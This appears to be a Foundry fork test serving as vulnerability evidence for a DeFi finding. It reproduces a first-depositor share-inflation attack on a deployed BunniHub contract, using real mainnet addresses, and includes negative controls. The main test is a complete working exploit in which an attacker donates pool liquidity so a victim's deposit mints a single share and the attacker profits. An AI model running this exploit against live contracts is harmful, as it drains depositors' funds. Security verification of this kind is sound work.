// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface Vm {
    function prank(address) external;
    function deal(address, uint256) external;
    function snapshotState() external returns (uint256);
    function revertToState(uint256) external returns (bool);
    function startPrank(address) external;
    function stopPrank() external;
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}
interface IWETH is IERC20 { function deposit() external payable; }
interface IUniV3Pool {
    function token0() external view returns (address);
    function token1() external view returns (address);
    function fee() external view returns (uint24);
    function slot0() external view returns (uint160 sqrtPriceX96, int24 tick, uint16, uint16, uint16, uint8, bool);
    function liquidity() external view returns (uint128);
    function positions(bytes32) external view returns (uint128, uint256, uint256, uint128, uint128);
    function mint(address recipient, int24 tickLower, int24 tickUpper, uint128 amount, bytes calldata data) external returns (uint256 amount0, uint256 amount1);
}
interface IBunniToken is IERC20 {
    function hub() external view returns (address);
    function totalSupply() external view returns (uint256);
    function pool() external view returns (address);
}
interface IBunniHub {
    struct BunniKey { address pool; int24 tickLower; int24 tickUpper; }
    struct DepositParams { BunniKey key; uint256 amount0Desired; uint256 amount1Desired; uint256 amount0Min; uint256 amount1Min; uint256 deadline; address recipient; }
    struct WithdrawParams { BunniKey key; address recipient; uint256 shares; uint256 amount0Min; uint256 amount1Min; uint256 deadline; }
    function deployBunniToken(BunniKey calldata key) external returns (address);
    function getBunniToken(BunniKey calldata key) external view returns (address);
    function deposit(DepositParams calldata params) external payable returns (uint256 shares, uint128 addedLiquidity, uint256 amount0, uint256 amount1);
    function withdraw(WithdrawParams calldata params) external returns (uint128 removedLiquidity, uint256 amount0, uint256 amount1);
    function owner() external view returns (address);
    function protocolFee() external view returns (uint256);
}

/// @notice Fork verification for EX-52 at pinned Ethereum block 26682715.
/// Deployed BunniHub 0xB508... executes directly on the fork.
contract BunniForkTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    IBunniHub constant HUB = IBunniHub(0xb5087F95643A9a4069471A28d32C569D9bd57fE4);
    IUniV3Pool constant POOL = IUniV3Pool(0x88e6A0c2dDD26FEEb64F039a2c41296FcB3f5640);
    IERC20 constant USDC = IERC20(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);
    IWETH constant WETH = IWETH(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
    address constant WHALE = 0xF977814e90dA44bFA03b6295A0616a897441aceC;
    address constant VICTIM = address(0xBEEF);
    address constant SAFE = 0x9a8FEe232DCF73060Af348a1B62Cdb0a19852d13;
    address constant ACTIVE_TOKEN = 0xC7127D2c18fd64e4c86F2f6D81f69f188FA95B66;
    address constant OWED_ZERO_TOKEN = 0x9DcD73e3Da9d7445875C4A310cB897A987969F62;
    address constant OWED_POOL = 0x56d6FA1FCa8e7153F25817F4c8f1E99579dDfa48;

    IBunniHub.BunniKey key;
    IBunniToken token;

    event log_named_uint(string key, uint256 val);
    event log_named_int(string key, int256 val);
    event log_named_address(string key, address val);

    function setUp() public {
        key = IBunniHub.BunniKey(address(POOL), -887200, 887200);
        vm.deal(address(this), 20 ether);
        WETH.deposit{value: 10 ether}();
        USDC.approve(address(HUB), type(uint256).max);
        WETH.approve(address(HUB), type(uint256).max);
        vm.prank(WHALE);
        USDC.transfer(address(this), 50e6);
        vm.deal(VICTIM, 5 ether);
        vm.prank(VICTIM);
        WETH.deposit{value: 2 ether}();
        vm.prank(WHALE);
        USDC.transfer(VICTIM, 50e6);
        vm.startPrank(VICTIM);
        USDC.approve(address(HUB), type(uint256).max);
        WETH.approve(address(HUB), type(uint256).max);
        vm.stopPrank();
    }

    receive() external payable {}

    function uniswapV3MintCallback(uint256 amount0Owed, uint256 amount1Owed, bytes calldata) external {
        require(msg.sender == address(POOL), "pool only");
        if (amount0Owed > 0) USDC.transfer(msg.sender, amount0Owed);
        if (amount1Owed > 0) WETH.transfer(msg.sender, amount1Owed);
    }

    function _depositAs(address who, uint256 a0, uint256 a1, address recipient) internal returns (uint256 shares, uint128 liq, uint256 u0, uint256 u1) {
        IBunniHub.DepositParams memory p = IBunniHub.DepositParams({
            key: key, amount0Desired: a0, amount1Desired: a1,
            amount0Min: 0, amount1Min: 0, deadline: type(uint256).max, recipient: recipient
        });
        vm.prank(who);
        (shares, liq, u0, u1) = HUB.deposit(p);
    }

    function _withdrawAs(address who, uint256 shares, address recipient) internal returns (uint128 liq, uint256 a0, uint256 a1) {
        IBunniHub.WithdrawParams memory p = IBunniHub.WithdrawParams({
            key: key, recipient: recipient, shares: shares,
            amount0Min: 0, amount1Min: 0, deadline: type(uint256).max
        });
        vm.prank(who);
        (liq, a0, a1) = HUB.withdraw(p);
    }

    function test_pin_state() public view {
        require(block.chainid == 1, "chain");
        require(address(HUB).code.length == 22781, "hub size");
        require(HUB.owner() == SAFE, "owner");
        require(HUB.protocolFee() == 1e17, "protocolFee");
        require(POOL.token0() == address(USDC), "token0");
        require(POOL.token1() == address(WETH), "token1");
        require(POOL.fee() == 500, "fee");
        require(HUB.getBunniToken(key) == address(0), "fresh key already used");
        require(IBunniToken(ACTIVE_TOKEN).totalSupply() == 56, "active supply");
        require(IBunniToken(OWED_ZERO_TOKEN).totalSupply() == 0, "owed zero supply");
        require(block.timestamp == 1797903707, "pin ts");
    }

    function test_poc_firstDepositorInflation_live() public {
        token = IBunniToken(HUB.deployBunniToken(key));
        require(token.hub() == address(HUB), "hub");
        require(token.totalSupply() == 0, "initial supply");

        uint256 attackerUsdcStart = USDC.balanceOf(address(this));
        uint256 attackerWethStart = WETH.balanceOf(address(this));

        (uint256 shares0, uint128 add0,,) = _depositAs(address(this), 1e6, 1e15, address(this));
        require(add0 > 1e9, "MIN_INITIAL_SHARES");
        _withdrawAs(address(this), shares0 - 1, address(this));
        require(token.totalSupply() == 1, "supply 1");
        require(token.balanceOf(address(this)) == 1, "attacker 1 share");
        emit log_named_uint("seed addedLiquidity", add0);

        uint256 snap = vm.snapshotState();
        (, uint128 victimLiq,,) = _depositAs(VICTIM, 10e6, 10e15, VICTIM);
        vm.revertToState(snap);
        require(victimLiq > 2, "victim liq");

        uint128 donation = uint128(victimLiq / 2);
        POOL.mint(address(HUB), key.tickLower, key.tickUpper, donation, "");
        bytes32 posKey = keccak256(abi.encodePacked(address(HUB), key.tickLower, key.tickUpper));
        (uint128 posLiq,,,,) = POOL.positions(posKey);
        require(posLiq == uint128(1 + donation), "seed+donation");

        uint256 victimUsdcBefore = USDC.balanceOf(VICTIM);
        uint256 victimWethBefore = WETH.balanceOf(VICTIM);
        (uint256 vShares, uint128 vLiq,,) = _depositAs(VICTIM, 10e6, 10e15, VICTIM);
        require(vShares == 1, "victim shares 1");
        require(token.totalSupply() == 2, "supply 2");
        uint256 victimUsdcLoss = victimUsdcBefore - USDC.balanceOf(VICTIM);
        uint256 victimWethLoss = victimWethBefore - WETH.balanceOf(VICTIM);

        (uint128 removed,,) = _withdrawAs(address(this), 1, address(this));
        require(token.totalSupply() == 1, "supply 1 after");
        require(token.balanceOf(VICTIM) == 1, "victim 1 share");

        int256 usdcDelta = int256(USDC.balanceOf(address(this))) - int256(attackerUsdcStart);
        int256 wethDelta = int256(WETH.balanceOf(address(this))) - int256(attackerWethStart);
        emit log_named_uint("victim addedLiquidity", victimLiq);
        emit log_named_uint("donated liquidity", donation);
        emit log_named_uint("victim minted shares", vShares);
        emit log_named_uint("victim used liquidity", vLiq);
        emit log_named_uint("attacker removed liquidity", removed);
        emit log_named_uint("victim usdc loss", victimUsdcLoss);
        emit log_named_uint("victim weth loss", victimWethLoss);
        emit log_named_int("attacker USDC delta", usdcDelta);
        emit log_named_int("attacker WETH delta", wethDelta);
        require(usdcDelta > 0, "attacker usdc profit");
        require(wethDelta > 0, "attacker weth profit");
    }

    /// Negative control 1: no donation -> victim receives proportional shares and
    /// attacker's 1 share withdraws only dust (no victim capture).
    function test_negative_control_no_donation() public {
        token = IBunniToken(HUB.deployBunniToken(key));
        uint256 attackerUsdcStart = USDC.balanceOf(address(this));
        uint256 attackerWethStart = WETH.balanceOf(address(this));
        (uint256 shares0, uint128 add0,,) = _depositAs(address(this), 1e6, 1e15, address(this));
        require(add0 > 1e9, "seed");
        _withdrawAs(address(this), shares0 - 1, address(this));
        require(token.totalSupply() == 1, "supply1");
        (uint256 vShares,,,) = _depositAs(VICTIM, 10e6, 10e15, VICTIM);
        emit log_named_uint("noDonation victim shares", vShares);
        require(vShares > 1e9, "victim should get proportional shares");
        _withdrawAs(address(this), 1, address(this));
        int256 usdcDelta = int256(USDC.balanceOf(address(this))) - int256(attackerUsdcStart);
        int256 wethDelta = int256(WETH.balanceOf(address(this))) - int256(attackerWethStart);
        emit log_named_int("noDonation USDC delta", usdcDelta);
        emit log_named_int("noDonation WETH delta", wethDelta);
        require(usdcDelta <= 2 && wethDelta <= 2, "no donation must not profit");
    }

    /// Negative control 2: dust first deposit (below MIN_INITIAL_SHARES) reverts.
    function test_negative_control_minInitialShares_reverts() public {
        token = IBunniToken(HUB.deployBunniToken(key));
        IBunniHub.DepositParams memory p = IBunniHub.DepositParams({
            key: key, amount0Desired: 1, amount1Desired: 1,
            amount0Min: 0, amount1Min: 0, deadline: type(uint256).max, recipient: address(this)
        });
        vm.prank(address(this));
        bool reverted = false;
        try HUB.deposit(p) { reverted = false; } catch { reverted = true; }
        emit log_named_uint("dust_deposit_reverted", reverted ? 1 : 0);
        require(reverted, "dust must revert");
    }

    /// Existing zero-supply token with 1 wei owed fees has no material value.
    function test_zero_supply_owed_token_no_value() public view {
        require(IBunniToken(OWED_ZERO_TOKEN).totalSupply() == 0, "zero");
        require(IBunniToken(OWED_ZERO_TOKEN).pool() == OWED_POOL, "owed pool");
        // Owed token documented in evidence/live_state.json: supply 0,
        // BunniHub pool position liquidity 1 wei, tokensOwed0/1 = 1 wei -> no material value.
        require(OWED_POOL.code.length > 0, "pool code");
    }
}
